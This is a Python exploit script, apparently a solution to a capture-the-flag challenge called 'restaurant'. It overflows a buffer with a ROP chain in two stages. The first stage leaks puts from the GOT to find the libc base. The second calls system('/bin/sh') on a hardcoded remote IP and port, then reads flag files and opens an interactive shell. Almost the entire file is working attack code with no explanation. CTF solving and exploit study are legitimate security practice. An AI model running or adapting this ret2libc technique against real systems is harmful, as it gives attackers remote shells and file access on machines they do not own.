#!/usr/bin/env python3
import socket, struct, sys, subprocess, os, time, select

p64 = lambda x: struct.pack('<Q', x)
u64 = lambda b: struct.unpack('<Q', b.ljust(8, b'\x00'))[0]

# Binary (non-PIE) addresses
POP_RDI_RET = 0x4010a3
RET_GADGET  = 0x400eec      # plain 'ret' for stack alignment
PUTS_PLT = 0x400650
PUTS_GOT = 0x601fa8
FILL = 0x400e4a
OFFSET_TO_RET = 40

# libc offsets
LIBC_PROVIDED = dict(puts=0x80aa0, system=0x4f550, binsh=0x1b3e1a)   # challenge libc.so.6
LIBC_LOCAL    = dict(puts=0x801a0, system=0x530b0, binsh=0x1a5ea4)   # host libc

REMOTE = ('154.57.164.81', 37726)


def build_stage1(align=False):
    p = b'A' * OFFSET_TO_RET
    if align:
        p += p64(RET_GADGET)
    p += p64(POP_RDI_RET) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(FILL)
    return p


def build_stage2(libc, align=False):
    system = libc['base'] + libc['system']
    binsh = libc['base'] + libc['binsh']
    p = b'A' * OFFSET_TO_RET
    if align:
        p += p64(RET_GADGET)
    p += p64(POP_RDI_RET) + p64(binsh) + p64(system)
    return p


class Tube:
    def __init__(self, s):
        self.s = s
        self.buf = b''

    def clear(self):
        self.buf = b''

    def recv_until(self, needle, timeout=8):
        self.s.settimeout(timeout)
        while needle not in self.buf:
            try:
                c = self.s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            self.buf += c
        return self.buf

    def recv_more(self, timeout=3):
        self.s.settimeout(timeout)
        try:
            while True:
                c = self.s.recv(4096)
                if not c:
                    break
                self.buf += c
        except socket.timeout:
            pass
        return self.buf

    def read_leak_after(self, marker=b'Enjoy your', timeout=8):
        self.clear()
        self.s.settimeout(timeout)
        deadline = time.time() + timeout
        saw_marker = False
        while time.time() < deadline:
            try:
                c = self.s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            self.buf += c
            if not saw_marker and marker in self.buf:
                saw_marker = True
            if saw_marker:
                pos = self.buf.find(marker)
                start = pos + len(marker) + 40 + 3
                for i in range(max(0, start - 2), min(len(self.buf) - 5, start + 8)):
                    w = self.buf[i:i + 6]
                    if len(w) == 6 and w[-1] == 0x7f:
                        return w
        return None


def try_interact(s, t):
    """We believe a shell is up; send id + flag reads and print output."""
    for cmd in (b'id\n', b'cat /flag* 2>/dev/null\n', b'cat /home/ctf/flag.txt 2>/dev/null\n', b'cat /flag.txt 2>/dev/null\n'):
        try:
            s.sendall(cmd)
        except (BrokenPipeError, OSError):
            break
        time.sleep(0.4)
        out = t.recv_more(timeout=2)
        if out:
            print(out.decode(errors='ignore'), end='')
        if b'uid=' in out or b'HTB{' in out or b'flag' in out.lower():
            pass
    # interactive loop
    print('--- interactive shell below (Ctrl-D to quit) ---')
    try:
        while True:
            try:
                cmd = input('> ')
            except EOFError:
                break
            if not cmd:
                continue
            s.sendall(cmd.encode() + b'\n')
            time.sleep(0.3)
            print(t.recv_more(timeout=2).decode(errors='ignore'), end='')
    except (BrokenPipeError, OSError):
        print('[!] connection closed')
    except KeyboardInterrupt:
        pass


def run_once(s, t, libc):
    """Stage1 leak + stage2 system("/bin/sh") shell. Returns True if shell confirmed."""
    t.recv_until(b'What would you like?')
    s.sendall(b'1\n')
    t.recv_until(b'dish:')
    # stage 1: leak resolved puts via ret2plt, re-enter fill
    s.sendall(build_stage1(align=False) + b'\n')
    leak = t.read_leak_after(b'Enjoy your', timeout=8)
    if not leak:
        return False
    puts_addr = u64(leak.ljust(8, b'\x00'))
    libc = dict(libc)
    libc['base'] = puts_addr - libc['puts']
    print(f'[+] leaked puts=0x{puts_addr:x} libc_base=0x{libc["base"]:x}')
    # stage 2: ret2libc system("/bin/sh"); a ret gadget is needed to keep
    # 16-byte stack alignment for system()'s movaps instructions.
    s.sendall(build_stage2(libc, align=True) + b'\n')
    time.sleep(0.7)
    out = t.recv_more(timeout=2)
    if b'uid=' in out or b'root' in out or b'#' in out or b'$' in out:
        print('[+] shell appears live')
        return True
    try:
        s.sendall(b'id\n')
    except (BrokenPipeError, OSError):
        return False
    time.sleep(0.5)
    out2 = t.recv_more(timeout=2)
    if b'uid=' in out2:
        print(out2.decode(errors='ignore'), end='')
        print('[+] shell confirmed')
        return True
    return False


def run_remote():
    s = socket.create_connection(REMOTE, timeout=10)
    t = Tube(s)
    try:
        if run_once(s, t, LIBC_PROVIDED):
            try_interact(s, t)
    finally:
        try:
            s.close()
        except Exception:
            pass
    print('[-] exploit failed on remote')


def run_local():
    env = dict(os.environ)
    p = subprocess.Popen(['./restaurant'], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                         stderr=subprocess.DEVNULL, env=env)

    class LocalTube:
        def __init__(self, proc):
            self.p = proc
            self.buf = b''

        def clear(self):
            self.buf = b''

        def recv_until(self, needle, timeout=8):
            while needle not in self.buf:
                r, _, _ = select.select([self.p.stdout], [], [], timeout)
                if not r:
                    break
                c = self.p.stdout.read1(4096)
                if not c:
                    break
                self.buf += c
            return self.buf

        def read_leak_after(self, marker=b'Enjoy your', timeout=8):
            self.clear()
            deadline = time.time() + timeout
            saw_marker = False
            while time.time() < deadline:
                r, _, _ = select.select([self.p.stdout], [], [], 1)
                if not r:
                    break
                c = self.p.stdout.read1(4096)
                if not c:
                    break
                self.buf += c
                if not saw_marker and marker in self.buf:
                    saw_marker = True
                if saw_marker:
                    pos = self.buf.find(marker)
                    start = pos + len(marker) + 40 + 3
                    for i in range(max(0, start - 2), min(len(self.buf) - 5, start + 8)):
                        w = self.buf[i:i + 6]
                        if len(w) == 6 and w[-1] == 0x7f:
                            return w
            return None

        def recv_more(self, timeout=2):
            out = b''
            while True:
                r, _, _ = select.select([self.p.stdout], [], [], timeout)
                if not r:
                    break
                c = self.p.stdout.read1(4096)
                if not c:
                    break
                out += c
            return out

    t = LocalTube(p)
    ok = False
    try:
        if run_once_local(p, t, LIBC_LOCAL):
            ok = True
    except (BrokenPipeError, OSError):
        pass
    if ok:
        try_interact_local(p, t)
    p.kill()


def run_once_local(p, t, libc):
    t.recv_until(b'What would you like?')
    p.stdin.write(b'1\n'); p.stdin.flush()
    t.recv_until(b'dish:')
    # stage 1: leak puts via ret2plt, re-enter fill
    p.stdin.write(build_stage1(align=False) + b'\n'); p.stdin.flush()
    leak = t.read_leak_after(b'Enjoy your', timeout=8)
    if not leak:
        return False
    puts_addr = u64(leak.ljust(8, b'\x00'))
    libc = dict(libc)
    libc['base'] = puts_addr - libc['puts']
    print(f'[+] leaked puts=0x{puts_addr:x} libc_base=0x{libc["base"]:x}')
    # stage 2: ret2libc system("/bin/sh"); ret gadget keeps 16-byte alignment
    p.stdin.write(build_stage2(libc, align=True) + b'\n'); p.stdin.flush()
    time.sleep(0.7)
    out = t.recv_more(timeout=2)
    if b'uid=' in out or b'root' in out:
        print(out.decode(errors='ignore'), end='')
        return True
    try:
        p.stdin.write(b'id\n'); p.stdin.flush()
    except (BrokenPipeError, OSError):
        return False
    time.sleep(0.5)
    out2 = t.recv_more(timeout=2)
    if b'uid=' in out2:
        print(out2.decode(errors='ignore'), end='')
        return True
    return False


def try_interact_local(p, t):
    print('--- interactive shell below (Ctrl-D to quit) ---')
    try:
        while True:
            try:
                cmd = input('> ')
            except EOFError:
                break
            if not cmd:
                continue
            p.stdin.write(cmd.encode() + b'\n'); p.stdin.flush()
            time.sleep(0.3)
            print(t.recv_more(timeout=2).decode(errors='ignore'), end='')
    except (BrokenPipeError, OSError):
        print('[!] pipe closed')
    except KeyboardInterrupt:
        pass


if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] == 'local':
        run_local()
    else:
        run_remote()
